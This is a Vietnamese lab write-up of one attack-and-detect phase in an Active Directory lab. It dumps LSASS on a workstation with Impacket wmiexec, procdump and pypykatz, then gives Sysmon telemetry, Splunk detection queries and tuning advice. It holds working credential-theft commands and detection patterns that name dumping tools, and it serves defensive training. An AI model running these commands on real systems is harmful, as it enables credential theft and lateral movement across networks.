# Phase 4 — Credential access / LSASS (T1003.001)

Bối cảnh: sau Kerberoasting, crack offline TGS hash, attacker thu được plaintext password của svc_web — account local admin trên WS01. Do đó credential này được sử dụng trực tiếp để lateral movement vào WS01. Ta tiến hành dump LSASS trên **WS01** (không phải DC), rồi dùng credential tìm được để tiếp cận DC. Đây là bước mở rộng blast radius trước khi sang DCSync.

## 1. Thực thi: dump LSASS bằng Procdump từ xa

Từ Kali, dùng Impacket để chạy lệnh từ xa với hash (không cần plaintext):

```bash
impacket-wmiexec \
  'LAB.LOCAL/svc_web:<LAB_SERVICE_PASSWORD>@10.10.10.132'
```

> Trong lab này mật khẩu của service account là chuỗi đơn giản nên crack xong, ta dùng luôn


Trong shell mở ra trên WS01, chạy Procdump với quyền SYSTEM (do psexec tạo service):

```cmd
C:\Windows\System32\procdump64.exe -accepteula -ma lsass.exe C:\Windows\Temp\lsass.dmp
```
![alt text](../images/image-12.png)

“Hành vi truy cập LSASS nhằm thu thập credential đã bị Microsoft Defender phát hiện và thực hiện remediation trước khi lsass.dmp được tạo thành công.”

Giả thiết: trong trường hợp Window Defender bị hacker tắt, thực hiện dump lsass thành công

![alt text](../images/image-13.png)

Tải dump về Kali để phân tích offline:

```bash
smbclient //10.10.10.132/ADMIN$ -U 'LAB.LOCAL\svc_web%<plaintext>'
get lsass.dmp
```
![alt text](../images/image-14.png)

Phân tích dump trên Linux bằng `pypykatz`:

```bash
pypykatz lsa minidump lsass.dmp
```
![alt text](../images/image-15.png)

Kết quả mong đợi: bảng credential gồm `admin01`, `svc_web`, `DC01$` và các SYSTEM account,
kèm NTLM hash. Đây chính là bằng chứng LSASS đã bị truy cập.

![alt text](../images/image-17.png)

```
authentication_id 9357635 (8ec943)
session_id 2
username admin01
domainname LAB
logon_server DC01
logon_time 2026-09-30T14:40:56.907643+00:00
sid <DOMAIN_SID>-1110
luid 9357635
        == MSV ==
                Username: admin01
                Domain: LAB
                LM: NA
                NT: <ADMIN01_NTLM_HASH>
                SHA1: <ADMIN01_SHA1>
                DPAPI: <ADMIN01_DPAPI>
        == WDIGEST [8ec943]==
                username admin01
                domainname LAB
                password None
                password (hex)
        == Kerberos ==
                Username: admin01
                Domain: LAB.LOCAL
                AES128 Key: <ADMIN01_NTLM_HASH>
                AES256 Key: <ADMIN01_AES256_KEY>
        == WDIGEST [8ec943]==
                username admin01
                domainname LAB
                password None
                password (hex)
        == DPAPI [8ec943]==
                luid 9357635
                key_guid 6a1d8ff8-8f37-45c5-ae56-fab44d15acca
                masterkey <ADMIN01_MASTERKEY>
                sha1_masterkey <ADMIN01_MASTERKEY_SHA1>

```




## 2. Telemetry sinh ra

| Nguồn | Event | Nội dung |
|---|---|---|
| Sysmon WS01 | **10** (ProcessAccess) | process từ xa mở handle tới `lsass.exe` với quyền cao |
| Sysmon WS01 | **1** (ProcessCreate) | `procdump64.exe` với `-ma lsass.exe` |
| Sysmon WS01 | **11** (FileCreate) | tạo file `C:\Windows\Temp\lsass.dmp` |
| Security WS01 | **5145** (Detailed File Share) | đọc file qua ADMIN$ |
| DC01 | **4672** | service account được cấp quyền đặc biệt |
| DC01 | **4624** type 3 | `svc_web` đăng nhập từ `10.10.10.132` |



## 3. Detection


```spl [LSASS Dump Attempt]
index=main
sourcetype="WinEventLog:Microsoft-Windows-Sysmon/Operational"
EventCode=1
| where NOT match(Image, "(?i)\\\\lsass\.exe$")
| where match(
    CommandLine,
    "(?i)(procdump(?:64)?\.exe.*(?:-ma|-mm).*lsass\.exe|procdump(?:64)?\.exe.*lsass\.exe.*\.dmp|comsvcs\.dll.*(?:MiniDump|MiniDumpW)|rundll32\.exe.*comsvcs\.dll.*(?:MiniDump|MiniDumpW)|MiniDumpWriteDump.*lsass)"
)
| table _time host User Image CommandLine ParentImage ProcessId
| sort - _time
```
![alt text](../images/image-24.png)


```spl [Credential Dump File Created]
index=main
sourcetype="WinEventLog:Microsoft-Windows-Sysmon/Operational"
EventCode=11
| where match(
    TargetFilename,
    "(?i)(lsass|sam|security|ntds)\.dmp$"
)
| eval detection="Credential Dump File Created"
| table _time host User Image TargetFilename detection
| sort - _time
```
![alt text](../images/image-33.png)


Dấu hiệu **procdump** (đáng cảnh báo hơn mimikatz vì ít false positive):

```spl
index=main EventCode=1 Image="*\\procdump*.exe"
| table _time Computer User Image CommandLine ParentImage
```

## 4. False positive và tuning

Sysmon 10 có thể phát sinh từ Defender/EDR, AV, credential provider, backup, Task Manager,
crash dump và công cụ hỗ trợ hợp lệ. Tuning theo:

1. `SourceImage` đã ký số và đường dẫn chuẩn.
2. `GrantedAccess` (quyền cao đáng chú ý hơn quyền đọc thông thường).
3. User/parent process/command line.
4. Có file dump mới (Sysmon 11/EDR) hay không.


**Điểm quan trọng:** Event 10 một mình là yếu. Nhưng chuỗi
`procdump.exe -ma lsass.exe` → `lsass.dmp` xuất hiện → `psexec/wmiexec` từ xa là bằng chứng
đủ mạnh để mở incident, vì cả ba đều hiếm khi xảy ra tự nhiên trên một workstation.

## 5. Bước tiếp theo

Từ credential lấy được trong dump, ta dùng `admin01` để tiếp cận DC → **Phase 5 (DCSync)**.
Đây là bước nối quan trọng: dump trên WS01 đã dẫn tới quyền trên DC.
